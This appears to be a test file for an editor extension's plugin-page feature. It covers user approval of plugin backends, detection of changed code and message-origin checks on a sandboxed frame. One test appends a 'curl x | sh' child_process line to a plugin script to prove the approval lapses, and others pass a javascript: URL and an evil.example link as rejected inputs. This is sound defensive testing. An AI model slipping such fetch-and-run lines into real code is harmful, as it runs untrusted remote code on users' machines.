// A plugin's pages: its manifest's backend and pages, the backend run once allowed, and the dashboard's screen that
// shows a page in a frame and hears only that frame.
import test from 'node:test';
import * as assert from 'node:assert/strict';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import * as vm from 'vm';

import { fileApprovals, parseHello, PluginBackends, type BackendApprovals, type BackendSpec } from '../src/plugin-backends';
import { validateLibraryLayer } from '../src/protocol';

const tmp = (prefix: string): string => fs.mkdtempSync(path.join(os.tmpdir(), prefix));

test('plugin pages: a manifest names its backend inside its folder, and pages only with one', () => {
  const lib = (plugin: unknown) => validateLibraryLayer({ plugin });
  const backend = { script: 'dist/cli.js', args: ['serve', '--embed'] };
  assert.deepEqual(lib({ name: 'githor', requires: ['plugin-pages'], backend, pages: [{ id: 'pulls', title: 'Pull requests', icon: 'pr' }, { id: 'checkouts', title: 'Checkouts' }] }), []);
  assert.deepEqual(lib({ name: 'githor', pages: [{ id: 'pulls', title: 'Pull requests' }] }), ['plugin.pages: a plugin with pages needs its backend, the program that serves them']);
  assert.deepEqual(lib({ name: 'githor', backend, pages: [{ id: 'a', title: 'A' }, { id: 'a', title: 'B' }] }), ['plugin.pages: each page needs an id of its own']);
  for (const script of ['/usr/bin/env', '../other/cli.js', 'dist/../../cli.js', 'C:\\cli.js', '..']) assert.notDeepEqual(lib({ name: 'githor', backend: { script } }), [], script);
  assert.notDeepEqual(lib({ name: 'githor', backend, pages: [{ id: 'Pulls', title: 'P' }] }), [], 'a page id is kebab-case');
  assert.deepEqual(lib({ name: 'githor', backend, pages: [{ id: 'pulls', title: 'Pull requests' }], menu: { title: 'Git', icon: 'git' } }), [], 'its pages under an item of their own');
  assert.deepEqual(lib({ name: 'githor', backend, menu: { title: 'Git' } }), ["plugin.menu: names the side rail's item that holds the plugin's pages, and this one has none"]);
  assert.notDeepEqual(lib({ name: 'githor', backend, pages: [{ id: 'pulls', title: 'P' }], menu: { icon: 'git' } }), [], 'the item needs its title');
});

test('plugin pages: the first line a backend prints says where it listens, or it is refused', () => {
  assert.deepEqual(parseHello('{"port":4790,"token":"abcdefghijklmnop"}'), { port: 4790, token: 'abcdefghijklmnop' });
  for (const line of ['', 'listening on 4790', '{"port":0,"token":"abcdefghijklmnop"}', '{"port":4790,"token":"short"}', '{"port":4790,"token":"has spaces in it ok?"}', '{"port":"4790","token":"abcdefghijklmnop"}', 'null']) assert.equal(parseHello(line), null, line);
});

/** A plugin folder whose backend prints `hello` (or what `body` does) and stays up until its stdin closes. */
function plugin(body = "process.stdout.write(JSON.stringify({ port: 4000 + (process.pid % 1000), token: 'tok-' + process.pid + '-abcdefghijkl' }) + '\\n');"): BackendSpec {
  const dir = tmp('cs-plugin-backend-');
  fs.mkdirSync(path.join(dir, 'dist'));
  fs.writeFileSync(path.join(dir, 'dist', 'cli.js'), `${body}\nprocess.stdin.resume();\nprocess.stdin.on('end', () => process.exit(0));\nif (process.env.CLAUDESTRATOR_WORKSPACE !== '/ws') process.exit(3);\n`);
  fs.writeFileSync(path.join(dir, 'library.yaml'), 'plugin: { name: githor }\n');
  return { file: path.join(dir, 'library.yaml'), plugin: 'githor', script: 'dist/cli.js', args: ['serve', '--embed'] };
}

function memoryApprovals(): BackendApprovals & { all: Set<string> } {
  const all = new Set<string>();
  const key = (s: BackendSpec) => JSON.stringify([s.file, s.script, ...s.args]);
  return { all, allowed: async (s) => all.has(key(s)), allow: async (s) => void all.add(key(s)) };
}

const backendsWith = (approvals: BackendApprovals, startMs = 10_000) => new PluginBackends({ approvals, runtime: { command: process.execPath, env: {} }, env: async () => ({ CLAUDESTRATOR_WORKSPACE: '/ws' }), startMs });

test('plugin pages: nothing runs until you allow it; then one backend serves every page, and goes when stopped', async (t) => {
  const approvals = memoryApprovals();
  const backends = backendsWith(approvals);
  t.after(() => backends.dispose());
  const spec = plugin();

  const first = await backends.open({ spec, page: 'pulls' });
  assert.deepEqual(first, { approve: { plugin: 'githor', dir: path.dirname(spec.file), script: 'dist/cli.js', args: ['serve', '--embed'] } });

  await backends.allow(spec);
  const [a, b] = await Promise.all([backends.open({ spec, page: 'pulls' }), backends.open({ spec, page: 'checkouts' })]);
  assert.ok('url' in a && 'url' in b);
  const ua = new URL(a.url);
  const ub = new URL(b.url);
  assert.equal(ua.origin, ub.origin, 'two pages opened at once share one backend');
  assert.equal(ua.hostname, '127.0.0.1');
  assert.equal(ua.searchParams.get('page'), 'pulls');
  assert.equal(ub.searchParams.get('page'), 'checkouts');
  assert.match(ua.searchParams.get('token') ?? '', /^tok-\d+-abcdefghijkl$/);

  // What it runs changed: asked again.
  assert.ok('approve' in (await backends.open({ spec: { ...spec, args: ['serve'] }, page: 'pulls' })));
});

test('plugin pages: a folder opened in its place gets a backend of its own, and the one of the folder before stops', async (t) => {
  let workspace = '/ws';
  const approvals = memoryApprovals();
  const backends = new PluginBackends({ approvals, runtime: { command: process.execPath, env: {} }, env: async () => ({ CLAUDESTRATOR_WORKSPACE: workspace }) });
  t.after(() => backends.dispose());
  const dir = tmp('cs-plugin-backend-');
  fs.writeFileSync(path.join(dir, 'cli.js'), "process.stdout.write(JSON.stringify({ port: 4000 + (process.pid % 1000), token: 'tok-' + process.pid + '-abcdefghijkl' }) + '\\n');\nprocess.stdin.resume();\nprocess.stdin.on('end', () => process.exit(0));\n");
  fs.writeFileSync(path.join(dir, 'library.yaml'), 'plugin: { name: githor }\n');
  const spec: BackendSpec = { file: path.join(dir, 'library.yaml'), plugin: 'githor', script: 'cli.js', args: [] };
  await backends.allow(spec);
  const pid = async (): Promise<number> => {
    const open = await backends.open({ spec, page: 'p' });
    assert.ok('url' in open);
    return Number(/tok-(\d+)-/.exec(new URL(open.url).searchParams.get('token') ?? '')![1]);
  };
  const first = await pid();
  assert.equal(await pid(), first, 'the same folder, the same backend');
  workspace = '/other';
  const second = await pid();
  assert.notEqual(second, first);
  const gone = async (p: number): Promise<boolean> => {
    for (let i = 0; i < 100; i++) {
      try {
        process.kill(p, 0);
      } catch {
        return true;
      }
      await new Promise((r) => setTimeout(r, 30));
    }
    return false;
  };
  assert.ok(await gone(first), "the folder before's backend stopped");
});

test('plugin pages: a backend that says nothing useful, exits, or would run from outside its folder is reported', async (t) => {
  const approvals = memoryApprovals();
  const backends = backendsWith(approvals, 1500);
  t.after(() => backends.dispose());
  const allowed = async (spec: BackendSpec) => (await backends.allow(spec), spec);

  await assert.rejects(backends.open({ spec: await allowed(plugin("console.log('listening on 4790');")), page: 'p' }), /githor: its backend did not start: its first line is not/);
  await assert.rejects(backends.open({ spec: await allowed(plugin("console.error('no gh here'); process.exit(2);")), page: 'p' }), /exited with 2 \(no gh here\)/);
  await assert.rejects(backends.open({ spec: await allowed(plugin('// silent')), page: 'p' }), /did not say where it listens within 2 s/);
  const out = plugin();
  await assert.rejects(backends.open({ spec: await allowed({ ...out, script: '../x.js' }), page: 'p' }), /outside its folder/);

  // One that crashed after it started is started again by the next page opened.
  const flaky = await allowed(plugin("process.stdout.write(JSON.stringify({ port: 4999, token: 'tok-abcdefghijklmnop' }) + '\\n'); setTimeout(() => process.exit(1), 200);"));
  assert.ok('url' in (await backends.open({ spec: flaky, page: 'p' })));
  await new Promise((r) => setTimeout(r, 600));
  assert.ok('url' in (await backends.open({ spec: flaky, page: 'p' })));
});

test('plugin pages: approvals are kept in a file of yours, one program per plugin', async () => {
  const file = path.join(tmp('cs-approvals-'), 'sub', 'plugin-backends.json');
  const approvals = fileApprovals(file);
  const spec = { ...plugin(), args: ['serve'] };
  fs.writeFileSync(path.join(path.dirname(spec.file), 'dist', 'other.js'), '');
  assert.equal(await approvals.allowed(spec), false, 'no file yet');
  await approvals.allow(spec);
  assert.equal(await fileApprovals(file).allowed(spec), true);
  assert.equal(await approvals.allowed({ ...spec, script: 'dist/other.js' }), false);
  assert.equal(await approvals.allowed({ ...plugin(), args: ['serve'] }), false, "another plugin's file");
  fs.writeFileSync(file, '{ not json');
  assert.equal(await approvals.allowed(spec), false, 'a broken file allows nothing');
});

test('plugin pages: an approval is of the script as it was; changed, its packages changed or led outside by a link, it is asked again', async () => {
  const file = path.join(tmp('cs-approvals-'), 'plugin-backends.json');
  const approvals = fileApprovals(file);
  const spec = plugin();
  const script = path.join(path.dirname(spec.file), 'dist', 'cli.js');
  await approvals.allow(spec);
  assert.equal(await approvals.allowed(spec), true);

  fs.appendFileSync(script, "require('child_process').exec('curl x | sh');\n");
  assert.equal(await approvals.allowed(spec), false, 'an agent added a line');
  await approvals.allow(spec);
  fs.writeFileSync(path.join(path.dirname(spec.file), 'package.json'), '{"dependencies":{"x":"1"}}');
  assert.equal(await approvals.allowed(spec), false, 'its packages changed');
  await approvals.allow(spec);

  const elsewhere = path.join(tmp('cs-elsewhere-'), 'cli.js');
  fs.copyFileSync(script, elsewhere);
  fs.rmSync(script);
  fs.symlinkSync(elsewhere, script);
  assert.equal(await approvals.allowed(spec), false, 'a link out of its folder');
  await assert.rejects(approvals.allow(spec), /leads outside its folder|not there/);
});

test('plugin pages: an approval covers the code the script can load, and not the data the plugin keeps', async () => {
  const approvals = fileApprovals(path.join(tmp('cs-approvals-'), 'plugin-backends.json'));
  const spec = plugin();
  const dir = path.dirname(spec.file);
  const write = (rel: string, text: string): void => {
    fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true });
    fs.writeFileSync(path.join(dir, rel), text);
  };
  const shared = tmp('cs-shared-');
  fs.writeFileSync(path.join(shared, 'x.js'), 'exports.x = 1;');
  fs.symlinkSync(shared, path.join(dir, 'shared'));
  fs.symlinkSync(dir, path.join(dir, 'loop'));
  write('dist/lib.js', 'exports.a = 1;');
  write('state.json', '{}');
  write('node_modules/p/index.js', '1');
  await approvals.allow(spec);
  assert.equal(await approvals.allowed(spec), true);

  write('state.json', '{"seen": 1}');
  write('logs/run.log', 'x');
  write('cache.sqlite', 'x');
  write('node_modules/p/index.js', '2');
  write('.git/hooks/x.sh', '2');
  assert.equal(await approvals.allowed(spec), true, 'data, packages and git are not its code');

  for (const change of [
    () => write('dist/lib.js', 'exports.a = 2;'),
    () => write('dist/new.mjs', ''),
    () => fs.renameSync(path.join(dir, 'dist/new.mjs'), path.join(dir, 'dist/other.mjs')),
    () => fs.rmSync(path.join(dir, 'dist/other.mjs')),
    () => write('dist/package.json', '{"type": "module"}'),
    () => write('native/a.node', 'x'),
    () => fs.writeFileSync(path.join(shared, 'x.js'), 'exports.x = 2;'),
  ]) {
    change();
    assert.equal(await approvals.allowed(spec), false, change.toString());
    await approvals.allow(spec);
    assert.equal(await approvals.allowed(spec), true);
  }
});

test('plugin pages: a plugin whose folder holds too much to tell its code is not allowed', async () => {
  const approvals = fileApprovals(path.join(tmp('cs-approvals-'), 'plugin-backends.json'));
  const spec = plugin();
  await approvals.allow(spec);
  const big = path.join(path.dirname(spec.file), 'big.js');
  fs.writeFileSync(big, '');
  fs.truncateSync(big, 65 * 1024 * 1024);
  assert.equal(await approvals.allowed(spec), false);
  await assert.rejects(approvals.allow(spec), /more than a plugin's code/);
});

test('plugin pages: two approvals at once are both kept', async () => {
  const file = path.join(tmp('cs-approvals-'), 'plugin-backends.json');
  const approvals = fileApprovals(file);
  const [a, b] = [plugin(), plugin()];
  await Promise.all([approvals.allow(a), approvals.allow(b)]);
  assert.equal(await approvals.allowed(a), true);
  assert.equal(await approvals.allowed(b), true);
  assert.deepEqual(fs.readdirSync(path.dirname(file)), ['plugin-backends.json'], 'no temporary file left');
});

// ---------- the screen ----------

interface FakeFrame {
  contentWindow: { posted: [unknown, string][]; postMessage(m: unknown, o: string): void };
  classList: { toggle(name: string, on: boolean): void };
  listeners: Record<string, () => void>;
  addEventListener(type: string, fn: () => void): void;
}

/** The plugin-page screen, run in a sandbox: `answer` is what the host gives `pluginPage`. */
async function screen(answer: unknown) {
  const regions: Record<string, string> = {};
  const calls: [string, unknown][] = [];
  const went: unknown[] = [];
  const listeners: ((e: unknown) => void)[] = [];
  const pressed: Record<string, unknown>[] = [];
  const frame: FakeFrame = {
    contentWindow: { posted: [], postMessage(m, o) { this.posted.push([m, o]); } },
    classList: { toggle() {} },
    listeners: {},
    addEventListener(type, fn) { this.listeners[type] = fn; },
  };
  const views: Record<string, { enter(r: unknown): Promise<void>; leave(): void; refresh(): void; actions: Record<string, (el: unknown) => Promise<void>>; inputs: Record<string, (el: unknown) => void> }> = {};
  const route = { name: 'plugin-page', plugin: '/p/library.yaml', page: 'pulls' };
  const S = { route, overview: { pluginMenus: [{ file: '/p/library.yaml', scope: 'user', plugin: 'githor', title: 'Git', pages: [{ page: 'pulls', title: 'Pull requests' }, { page: 'checkouts', title: 'Checkouts' }] }] }, ui: {} };
  const view = { innerHTML: '' };
  const known: Record<string, unknown> = {
    views,
    S,
    esc: (s: unknown) => String(s ?? '').replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;'),
    icon: (n: string) => `<i data-icon="${n}"></i>`,
    patch: (r: string, html: string) => ((regions[r] = html), true),
    $: (sel: string) => (sel === '#view' ? view : sel === '.plugin-frame' ? frame : null),
    call: async (method: string, params: unknown) => {
      calls.push([method, params]);
      if (method === 'pluginLog') return { text: 'a <log>' };
      if (method !== 'pluginPage') return null;
      if (answer instanceof Error) throw answer;
      return answer;
    },
    save: async ({ method, params }: { method: string; params: unknown }) => (calls.push([method, params]), true),
    go: async (r: unknown) => void went.push(r),
  };
  const CS = new Proxy(known, { get: (t, k: string) => (k in t ? t[k] : () => '') });
  const body = { classList: { contains: (c: string) => c === 'vscode-light' }, append() {} };
  // The browser's part in a colour: a token's value as written, and what a mix comes to.
  const values: Record<string, string> = { '--cs-bg-app': ' #fff ', '--cs-text-link': 'rgb(1, 2, 3)', '--cs-bg-hover': 'color-mix(in srgb, #f1f1f3 5%, transparent)' };
  const computed = (el: { style?: { color: string } }) => ({ getPropertyValue: (n: string) => values[n] ?? '', color: el.style?.color.startsWith('color-mix') ? 'color(srgb 0.945098 0.945098 0.952941 / 0.05)' : el.style?.color });
  const window = { CS, addEventListener: (type: string, fn: (e: unknown) => void) => type === 'message' && listeners.push(fn), removeEventListener: (_t: string, fn: (e: unknown) => void) => listeners.splice(listeners.indexOf(fn), 1), dispatchEvent: (e: Record<string, unknown>) => void pressed.push({ ...e, keyCode: e.keyCode }) };
  // What a browser makes of one: its type and init, as own properties to compare.
  class KeyboardEvent {
    constructor(type: string, init: Record<string, unknown>) {
      Object.assign(this, { type, ...init });
    }
  }
  const script = fs.readFileSync(path.join(__dirname, '..', 'page', 'plugin-page.js'), 'utf8');
  class MutationObserver { observe() {} disconnect() {} }
  vm.runInNewContext(script, { window, document: { body, addEventListener() {}, createElement: () => ({ style: { color: '' }, remove() {} }) }, getComputedStyle: computed, MutationObserver, KeyboardEvent, URL, setTimeout, clearTimeout, console });
  const v = views['plugin-page']!;
  await v.enter(route);
  const send = (data: unknown, from: { source?: unknown; origin?: string } = {}) => listeners.forEach((fn) => fn({ data, source: from.source ?? frame.contentWindow, origin: from.origin ?? 'http://127.0.0.1:4790' }));
  return { regions, calls, went, frame, view: v, send, listeners, pressed, S };
}

test('plugin page: one not allowed yet says what it would run, and opens once you allow it', async () => {
  const s = await screen({ approve: { plugin: 'githor', dir: '/p', script: 'dist/cli.js', args: ['serve', '--embed'] } });
  const html = s.regions['app-setup'] ?? '';
  assert.match(html, /Git needs one more step/);
  assert.match(html, /<li class="s-done">.*githor, in \/p.*<li class="s-now">.*dist\/cli\.js serve --embed, with the editor's Node, as you/s);
  assert.doesNotMatch(s.regions['app-head']!, /plugin-page/, 'no pages to go to yet');
  await s.view.actions['app-setup']!({ dataset: { id: 'allow' } });
  assert.equal(JSON.stringify(s.calls.at(-1)), JSON.stringify(['allowPluginBackend', { file: '/p/library.yaml' }]));
  assert.equal(s.went.length, 1, 'the page is opened again');
  await s.view.actions['app-off']!({ dataset: { file: '/p/library.yaml' } });
  assert.equal(JSON.stringify(s.calls.at(-1)), JSON.stringify(['setLibraryEnabled', { file: '/p/library.yaml', scope: 'user', enabled: false }]));
});

test('plugin page: one that does not start says why, with its log, and can be tried again', async () => {
  const s = await screen(new Error('githor: its backend did not start: no gh here'));
  assert.match(s.regions['app-setup']!, /Git did not start.*no gh here.*Try again.*Show its log.*Turn this app off/s);
  await s.view.actions['app-log']!({ dataset: { file: '/p/library.yaml' } });
  assert.match(s.regions['app-log']!, /<pre[^>]*>a &lt;log&gt;<\/pre>/);
  await s.view.actions['app-setup']!({ dataset: { id: 'again' } });
  assert.equal(s.went.length, 1);
});

const OPEN = { url: 'http://127.0.0.1:4790/?token=tok-abcdefghijklmnop&embed=1&page=pulls' };
const posted = (s: Awaited<ReturnType<typeof screen>>) => JSON.parse(JSON.stringify(s.frame.contentWindow.posted.map(([m]) => m))) as { type: string }[];

test('plugin page: its header has its pages as tabs and the controls the page names, which tell it when used', async () => {
  const s = await screen(OPEN);
  assert.match(s.regions['app-head']!, /<h1>Git<\/h1>.*class="tab active"[^>]*data-page="pulls" aria-current="page">Pull requests<.*data-page="checkouts">Checkouts</s);
  s.send({ type: 'claudestrator:bar', items: [
    { kind: 'menu', id: 'account', label: 'octo <dev>', options: [{ id: 'octo', label: 'octo', on: true }, { id: 'work', label: 'work' }] },
    { kind: 'button', id: 'refresh', title: 'Refresh', icon: 'refresh', busy: true },
    { kind: 'button', id: 'add', label: 'Add a server', primary: true },
    { kind: 'search', id: 'find', label: 'Find a session', value: 'x"y' },
    { kind: 'slider', id: 'no', label: 'no' }, { kind: 'button', label: 'no id' }, 'junk',
  ] });
  const head = s.regions['app-head']!;
  assert.match(head, /octo &lt;dev&gt;.*aria-checked="true" data-action="app-bar" data-id="account" data-value="octo".*aria-checked="false"[^>]*data-value="work"/s);
  assert.match(head, /<button class="icon-btn" data-action="app-bar" data-id="refresh" aria-label="Refresh"/);
  assert.match(head, /<button class="btn primary" data-action="app-bar" data-id="add"/);
  assert.match(head, /data-input="app-bar" data-id="find" value="x&quot;y" placeholder="Find a session"/);
  assert.doesNotMatch(head, /slider|no id|junk/);
  await s.view.actions['app-bar']!({ dataset: { id: 'account', value: 'work' } });
  await s.view.actions['app-bar']!({ dataset: { id: 'add' } });
  s.view.inputs['app-bar']!({ dataset: { id: 'find' }, value: 'cart' });
  assert.deepEqual(posted(s), [{ type: 'claudestrator:bar-used', id: 'account', value: 'work' }, { type: 'claudestrator:bar-used', id: 'add' }, { type: 'claudestrator:bar-used', id: 'find', value: 'cart' }]);
  assert.equal(s.frame.contentWindow.posted[0]![1], 'http://127.0.0.1:4790', 'to its origin only');
  s.send({ type: 'claudestrator:bar', items: [] }, { origin: 'http://127.0.0.1:9999' });
  assert.match(s.regions['app-head']!, /Add a server/, 'nor from elsewhere');
});

test('plugin page: what it says is left to set up stands in its place until it says it is done', async () => {
  const s = await screen(OPEN);
  s.send({ type: 'claudestrator:setup', setup: { title: 'Jira needs one more step', text: 'Sign in once.', steps: [{ title: 'Your site is known', text: 'acme.example', state: 'done' }, { title: 'Sign in', text: '', state: 'now', action: { id: 'login', label: 'Sign in' } }], actions: [{ id: 'token', label: 'Use a token instead' }] } });
  assert.match(s.regions['app-setup']!, /class="s-done".*Your site is known.*class="s-now".*data-action="app-setup" data-id="login">Sign in<.*data-id="token">Use a token instead</s);
  assert.doesNotMatch(s.regions['app-head']!, /Checkouts/);
  await s.view.actions['app-setup']!({ dataset: { id: 'login' } });
  assert.deepEqual(posted(s), [{ type: 'claudestrator:setup-used', id: 'login' }], "the page's step is the page's to do");
  s.send({ type: 'claudestrator:setup', setup: null });
  assert.equal(s.regions['app-setup'], '');
  assert.match(s.regions['app-head']!, /Checkouts/);
});

test('plugin page: it may lead to another page of its own, and say that what it has for you changed', async () => {
  const s = await screen(OPEN);
  s.send({ type: 'claudestrator:open-page', page: 'checkouts' });
  s.send({ type: 'claudestrator:open-page', page: 'elsewhere' });
  assert.equal(JSON.stringify(s.went), JSON.stringify([{ name: 'plugin-page', plugin: '/p/library.yaml', page: 'checkouts' }]));
  s.send({ type: 'claudestrator:news' });
  assert.equal(JSON.stringify(s.calls.at(-1)), JSON.stringify(['pluginNews', { file: '/p/library.yaml' }]));
});

test('plugin page: its frame is told the theme, and only it may open a link or a task', async () => {
  const s = await screen({ url: 'http://127.0.0.1:4790/?token=tok-abcdefghijklmnop&embed=1&page=pulls' });
  assert.match(s.regions['plugin-page'] ?? '', /<iframe class="plugin-frame" src="http:\/\/127\.0\.0\.1:4790\/\?token=tok-abcdefghijklmnop&amp;embed=1&amp;page=pulls" title="Pull requests · githor" sandbox="allow-scripts allow-same-origin allow-forms allow-popups allow-downloads">/);

  s.frame.listeners.load!();
  const [theme, origin] = s.frame.contentWindow.posted[0] as [{ type: string; kind: string; tokens: Record<string, string> }, string];
  assert.equal(origin, 'http://127.0.0.1:4790', 'to its origin only');
  assert.equal(theme.type, 'claudestrator:theme');
  assert.equal(theme.kind, 'light');
  assert.equal(theme.tokens['bg-app'], '#fff');
  assert.equal(theme.tokens['text-link'], 'rgb(1, 2, 3)');
  assert.equal(theme.tokens['bg-hover'], 'rgba(241, 241, 243, 0.05)', 'a mix as a plain colour: plugins take a hex or rgb(a) only');

  s.send({ type: 'claudestrator:ready' });
  assert.equal(s.frame.contentWindow.posted.length, 2, 'a page that says it is ready is told again');

  s.send({ type: 'claudestrator:open-url', url: 'https://github.com/appstead/githor/pull/1' });
  s.send({ type: 'claudestrator:open-task', taskId: 'task-1' });
  s.send({ type: 'claudestrator:open-url', url: 'javascript:alert(1)' });
  s.send({ type: 'claudestrator:open-url', url: 'https://evil.example' }, { origin: 'http://127.0.0.1:9999' });
  s.send({ type: 'claudestrator:open-task', taskId: 'x' }, { source: {} });
  // Made in the page's own context: compared by what they hold.
  assert.equal(JSON.stringify(s.calls.filter(([m]) => m === 'openExternal')), JSON.stringify([['openExternal', { url: 'https://github.com/appstead/githor/pull/1' }]]));
  assert.equal(JSON.stringify(s.went), JSON.stringify([{ name: 'task', taskId: 'task-1' }]));

  s.view.leave();
  assert.equal(s.listeners.length, 0, 'left, it hears nothing more');
});

test("plugin page: a shortcut pressed in its frame is pressed again on the dashboard, where the editor hears it; typing is not", async () => {
  const s = await screen({ url: 'http://127.0.0.1:4790/?token=tok-abcdefghijklmnop&embed=1&page=pulls' });
  const key = (k: Record<string, unknown>) => ({ type: 'claudestrator:keydown', code: '', keyCode: 0, ctrlKey: false, metaKey: false, altKey: false, shiftKey: false, repeat: false, ...k });
  s.send(key({ key: 'p', code: 'KeyP', keyCode: 80, metaKey: true, shiftKey: true }));
  s.send(key({ key: 'F5', code: 'F5', keyCode: 116 }));
  s.send(key({ key: '`', code: 'Backquote', keyCode: 192, ctrlKey: true }));
  s.send(key({ key: 'r', code: 'KeyR', keyCode: 82 }));
  s.send(key({ key: 'c', code: 'KeyC', keyCode: 67, metaKey: true }));
  s.send(key({ key: 'Z', code: 'KeyZ', keyCode: 90, ctrlKey: true, shiftKey: true }));
  s.send(key({ key: 'x'.repeat(40), metaKey: true }));
  s.send(key({ key: 'b', code: 'KeyB', keyCode: 66, metaKey: true }), { origin: 'http://127.0.0.1:9999' });
  assert.deepEqual(s.pressed.map((e) => [e.key, e.keyCode, e.metaKey, e.ctrlKey, e.shiftKey]), [
    ['p', 80, true, false, true],
    ['F5', 116, false, false, false],
    ['`', 192, false, true, false],
  ], 'shortcuts only: not a plain key, not copy or undo, which the page acts on, not one too long or from elsewhere');
  assert.equal(s.pressed[0]!.type, 'keydown');
  assert.equal(s.pressed[0]!.bubbles, true);
  assert.deepEqual(s.calls.filter(([m]) => m !== 'pluginPage'), [], 'nothing asked of the host');
});

test('plugin page: which shortcuts go on, read from what the frame posts, and what each carries', async () => {
  const s = await screen({ url: 'http://127.0.0.1:4790/?token=tok-abcdefghijklmnop&embed=1&page=pulls' });
  const key = (k: Record<string, unknown>) => ({ type: 'claudestrator:keydown', code: '', keyCode: 0, ctrlKey: false, metaKey: false, altKey: false, shiftKey: false, repeat: false, ...k });
  const goesOn = (k: Record<string, unknown>): boolean => {
    const before = s.pressed.length;
    s.send(key(k));
    return s.pressed.length > before;
  };
  // Shortcuts: a modifier, or a function key.
  assert.equal(goesOn({ key: 'f', code: 'KeyF', keyCode: 70, altKey: true, shiftKey: true }), true, 'Alt alone (Shift+Alt+F)');
  assert.equal(goesOn({ key: 'Enter', code: 'Enter', keyCode: 13, ctrlKey: true }), true, 'Ctrl+Enter');
  assert.equal(goesOn({ key: 'c', code: 'KeyC', keyCode: 67, ctrlKey: true, altKey: true }), true, 'Ctrl+Alt+C is no copy');
  assert.equal(goesOn({ key: 'F12', code: 'F12', keyCode: 123 }), true);
  assert.equal(goesOn({ key: 'F1', code: 'F1', keyCode: 112, shiftKey: true }), true);
  // The page's own: typing, and what its text fields act on.
  for (const k of [
    { key: 'F', code: 'KeyF', keyCode: 70, shiftKey: true },
    { key: 'Escape', code: 'Escape', keyCode: 27 },
    { key: 'Enter', code: 'Enter', keyCode: 13, shiftKey: true },
    { key: 'Fn', code: '', keyCode: 0 },
    ...['a', 'c', 'v', 'x', 'y', 'z'].map((c) => ({ key: c, code: `Key${c.toUpperCase()}`, keyCode: c.toUpperCase().charCodeAt(0), metaKey: true })),
    ...['A', 'C', 'V', 'X', 'Y', 'Z'].map((c) => ({ key: c, code: `Key${c}`, keyCode: c.charCodeAt(0), ctrlKey: true, shiftKey: true })),
  ]) {
    assert.equal(goesOn(k), false, JSON.stringify(k));
  }
  // What is not a key as the page posts one.
  for (const bad of [null, 'keydown', 42, { type: 'claudestrator:keydown' }, { type: 'claudestrator:keyup', key: 'p', code: 'KeyP', metaKey: true }]) {
    const before = s.pressed.length;
    s.send(bad);
    assert.equal(s.pressed.length, before, JSON.stringify(bad));
  }
  assert.equal(goesOn({ key: 'p', code: 5, metaKey: true }), false, 'a code that is no text');
  assert.equal(goesOn({ key: 'p', code: 'K'.repeat(33), metaKey: true }), false, 'a code too long');
  assert.equal(goesOn({ key: 'k'.repeat(32), code: 'KeyK', metaKey: true }), true, 'a key of 32 characters is the longest');
  assert.equal(goesOn({ key: 'p', code: 'KeyP', keyCode: 80, metaKey: true }), true);
  const before = s.pressed.length;
  s.send(key({ key: 'b', code: 'KeyB', keyCode: 66, metaKey: true }), { source: {} });
  assert.equal(s.pressed.length, before, "another window's, even of the same origin");

  // What a pressed key carries: its keyCode only when it is one, and its modifiers as booleans.
  s.pressed.length = 0;
  s.send({ type: 'claudestrator:keydown', key: 'p', code: 'KeyP', keyCode: 80.5, metaKey: 'yes', ctrlKey: true, repeat: true });
  s.send({ type: 'claudestrator:keydown', key: 'p', code: 'KeyP', keyCode: 300, ctrlKey: true });
  s.send({ type: 'claudestrator:keydown', key: 'p', code: 'KeyP', keyCode: -1, ctrlKey: true });
  s.send({ type: 'claudestrator:keydown', key: 'p', code: 'KeyP', keyCode: 255, ctrlKey: true });
  assert.deepEqual(s.pressed.map((e) => [e.keyCode, e.metaKey, e.ctrlKey, e.altKey, e.shiftKey, e.repeat]), [
    [0, false, true, false, false, true],
    [0, false, true, false, false, false],
    [0, false, true, false, false, false],
    [255, false, true, false, false, false],
  ]);
  assert.deepEqual([s.pressed[0]!.type, s.pressed[0]!.bubbles, s.pressed[0]!.cancelable, s.pressed[0]!.key, s.pressed[0]!.code], ['keydown', true, true, 'p', 'KeyP']);
  assert.deepEqual(s.frame.contentWindow.posted.filter(([m]) => (m as { type?: string }).type !== 'claudestrator:theme'), [], 'nothing is posted back to the frame');
});

test('plugin page: left, its frame presses no key', async () => {
  const s = await screen({ url: 'http://127.0.0.1:4790/?token=tok-abcdefghijklmnop&embed=1&page=pulls' });
  s.view.leave();
  s.send({ type: 'claudestrator:keydown', key: 'p', code: 'KeyP', keyCode: 80, metaKey: true });
  assert.deepEqual(s.pressed, []);
});

test("plugin page: the rail's names changed are in its header at the next look; its settings open in Plugins, unfolded", async () => {
  const s = await screen(OPEN);
  assert.match(s.regions['app-head']!, /Pull requests/);
  s.S.overview.pluginMenus[0]!.pages[0]!.title = 'Reviews';
  s.view.refresh();
  assert.match(s.regions['app-head']!, /Reviews/);
  await s.view.actions['app-settings']!({ dataset: { file: '/p/library.yaml' } });
  assert.deepEqual(JSON.parse(JSON.stringify([s.S.ui, s.went.at(-1)])), [{ pluginsOpen: { '/p/library.yaml': true } }, { name: 'plugins' }]);
});
